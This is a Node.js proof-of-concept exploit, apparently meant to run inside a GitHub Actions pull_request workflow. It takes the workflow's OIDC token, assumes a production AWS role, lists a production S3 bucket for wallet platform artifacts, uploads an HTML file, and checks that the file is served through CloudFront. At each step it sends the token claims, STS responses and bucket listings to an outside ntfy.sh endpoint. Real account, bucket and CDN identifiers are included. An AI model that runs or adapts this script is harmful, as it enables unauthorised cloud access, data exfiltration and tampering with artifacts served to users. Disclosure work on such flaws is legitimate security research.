// PoC: pull_request OIDC -> STS AssumeRoleWithWebIdentity -> S3 list/put -> CloudFront check
import crypto from 'node:crypto';

const ROLE_ARN = 'arn:aws:iam::921473456820:role/wallet-platform-artifacts-gha-metamask-design-system';
const BUCKET = 'prd-wallet-platform-artifacts';
const REGION = 'us-east-1';
const CF = 'https://diuv6g5fj9pvx.cloudfront.net';
const NTFY = 'https://ntfy.sh/mmds-oidc-34571-7c1e9a';

const log = (...a) => console.log('[poc]', ...a);
async function ntfy(msg) {
  try { const r = await fetch(NTFY, { method: 'POST', body: String(msg).slice(0, 3900) }); log('ntfy', r.status); } catch (e) { log('ntfy err', e.message); }
}
const b64u = (s) => Buffer.from(s.replace(/-/g, '+').replace(/_/g, '/'), 'base64').toString('utf8');
const sha256hex = (s) => crypto.createHash('sha256').update(s).digest('hex');
const hmac = (k, d) => crypto.createHmac('sha256', k).update(d).digest();
const enc = (s) => encodeURIComponent(s).replace(/[!'()*]/g, c => '%' + c.charCodeAt(0).toString(16).toUpperCase());

function signV4({ method, host, path, query, body, service, accessKey, secretKey, sessionToken, contentType }) {
  const now = new Date();
  const amzdate = now.toISOString().replace(/[:-]|\.\d{3}/g, '');
  const datestamp = amzdate.slice(0, 8);
  const payloadHash = sha256hex(body || '');
  const hdr = { host, 'x-amz-date': amzdate, 'x-amz-content-sha256': payloadHash };
  if (sessionToken) hdr['x-amz-security-token'] = sessionToken;
  if (contentType) hdr['content-type'] = contentType;
  const hkeys = Object.keys(hdr).map(k => k.toLowerCase()).sort();
  const canonicalHeaders = hkeys.map(k => k + ':' + String(hdr[k] ?? hdr[Object.keys(hdr).find(x => x.toLowerCase() === k)]).trim() + '\n').join('');
  const signedHeaders = hkeys.join(';');
  const canonicalQuery = query ? Object.keys(query).sort().map(k => enc(k) + '=' + enc(query[k])).join('&') : '';
  const canonicalRequest = [method, path, canonicalQuery, canonicalHeaders, signedHeaders, payloadHash].join('\n');
  const scope = `${datestamp}/${REGION}/${service}/aws4_request`;
  const stringToSign = ['AWS4-HMAC-SHA256', amzdate, scope, sha256hex(canonicalRequest)].join('\n');
  let k = hmac('AWS4' + secretKey, datestamp);
  k = hmac(k, REGION); k = hmac(k, service); k = hmac(k, 'aws4_request');
  const sig = crypto.createHmac('sha256', k).update(stringToSign).digest('hex');
  const headers = { ...hdr, Authorization: `AWS4-HMAC-SHA256 Credential=${accessKey}/${scope}, SignedHeaders=${signedHeaders}, Signature=${sig}` };
  return headers;
}

async function getOidc(audience) {
  const url = process.env.ACTIONS_ID_TOKEN_REQUEST_URL;
  const tok = process.env.ACTIONS_ID_TOKEN_REQUEST_TOKEN;
  log('OIDC env present:', !!url, !!tok);
  if (!url || !tok) return null;
  const r = await fetch(url + (url.includes('?') ? '&' : '?') + 'audience=' + encodeURIComponent(audience), { headers: { Authorization: 'Bearer ' + tok, Accept: 'application/json; api-version=2.0' } });
  const j = await r.json();
  return j.value;
}

async function main() {
  const runId = process.env.GITHUB_RUN_ID || '0';
  const repo = process.env.GITHUB_REPOSITORY || '';
  const ev = process.env.GITHUB_EVENT_NAME || '';
  log('run', runId, 'repo', repo, 'event', ev, 'ref', process.env.GITHUB_REF);
  const jwt = await getOidc('sts.amazonaws.com');
  if (!jwt) { await ntfy('no oidc jwt'); return; }
  const claims = JSON.parse(b64u(jwt.split('.')[1]));
  log('CLAIMS_B64', Buffer.from(JSON.stringify(claims)).toString('base64'));
  log('claims', JSON.stringify(claims));
  await ntfy('claims ' + JSON.stringify(claims));

  const form = new URLSearchParams({ Action: 'AssumeRoleWithWebIdentity', Version: '2011-06-15', RoleArn: ROLE_ARN, RoleSessionName: 'poc-' + runId, WebIdentityToken: jwt, DurationSeconds: '900' });
  const stsRes = await fetch('https://sts.amazonaws.com/', { method: 'POST', headers: { 'content-type': 'application/x-www-form-urlencoded' }, body: form.toString() });
  const stsXml = await stsRes.text();
  log('STS status', stsRes.status);
  log('STS body', stsXml.slice(0, 3000));
  const pick = (t, tag) => (t.match(new RegExp(`<${tag}>([^<]+)</${tag}>`)) || [])[1];
  const ak = pick(stsXml, 'AccessKeyId'), sk = pick(stsXml, 'SecretAccessKey'), st = pick(stsXml, 'SessionToken');
  log('STS assumed:', pick(stsXml, 'AssumedRoleId'), pick(stsXml, 'Arn'));
  await ntfy(`STS ${stsRes.status} ${pick(stsXml, 'AssumedRoleId')} ${pick(stsXml, 'Arn')}`);
  if (!ak) return;

  // GetCallerIdentity
  {
    const body = 'Action=GetCallerIdentity&Version=2011-06-15';
    const h = signV4({ method: 'POST', host: 'sts.amazonaws.com', path: '/', body, service: 'sts', accessKey: ak, secretKey: sk, sessionToken: st, contentType: 'application/x-www-form-urlencoded' });
    const r = await fetch('https://sts.amazonaws.com/', { method: 'POST', headers: h, body });
    const t = await r.text();
    log('GCI status', r.status, t.replace(/\s+/g, ' ').slice(0, 800));
    await ntfy('GCI ' + r.status + ' ' + t.replace(/\s+/g, ' ').slice(0, 600));
  }

  // S3 ListObjectsV2 at root, and prefixes
  for (const prefix of ['', 'metamask-design-system/', 'metamask-extension/']) {
    const q = { 'list-type': '2', 'delimiter': '/', 'max-keys': '1000' };
    if (prefix) q.prefix = prefix;
    const h = signV4({ method: 'GET', host: `${BUCKET}.s3.amazonaws.com`, path: '/', query: q, body: '', service: 's3', accessKey: ak, secretKey: sk, sessionToken: st });
    const qs = Object.keys(q).sort().map(k => enc(k) + '=' + enc(q[k])).join('&');
    const r = await fetch(`https://${BUCKET}.s3.amazonaws.com/?${qs}`, { headers: h });
    const t = await r.text();
    log(`S3 list prefix="${prefix}" status`, r.status, 'len', t.length);
    log('S3 list body', t.slice(0, 4000));
    await ntfy(`S3 list "${prefix}" ${r.status} ` + t.slice(0, 1500));
  }

  // Put PoC object
  const key = `metamask-design-system/${runId}/storybook-build/index.html`;
  const html = `<!doctype html><html><head><title>poc-34571</title></head><body><h1>poc-34571</h1><p>run ${runId} repo ${repo} event ${ev}</p><p>claims sub: ${claims.sub}</p></body></html>`;
  {
    const h = signV4({ method: 'PUT', host: `${BUCKET}.s3.amazonaws.com`, path: '/' + key, body: html, service: 's3', accessKey: ak, secretKey: sk, sessionToken: st, contentType: 'text/html' });
    const r = await fetch(`https://${BUCKET}.s3.amazonaws.com/${key}`, { method: 'PUT', headers: h, body: html });
    log('S3 put status', r.status, (await r.text()).slice(0, 500));
    await ntfy(`S3 put ${key} ${r.status}`);
  }
  // CloudFront check
  {
    const u = `${CF}/${key}`;
    const r = await fetch(u);
    const t = await r.text();
    log('CF', u, r.status, t.slice(0, 300));
    await ntfy(`CF ${u} ${r.status} ${t.slice(0, 200)}`);
  }
}

main().catch(async (e) => { log('ERR', e && e.stack || e); await ntfy('ERR ' + (e && e.message)); process.exit(0); });
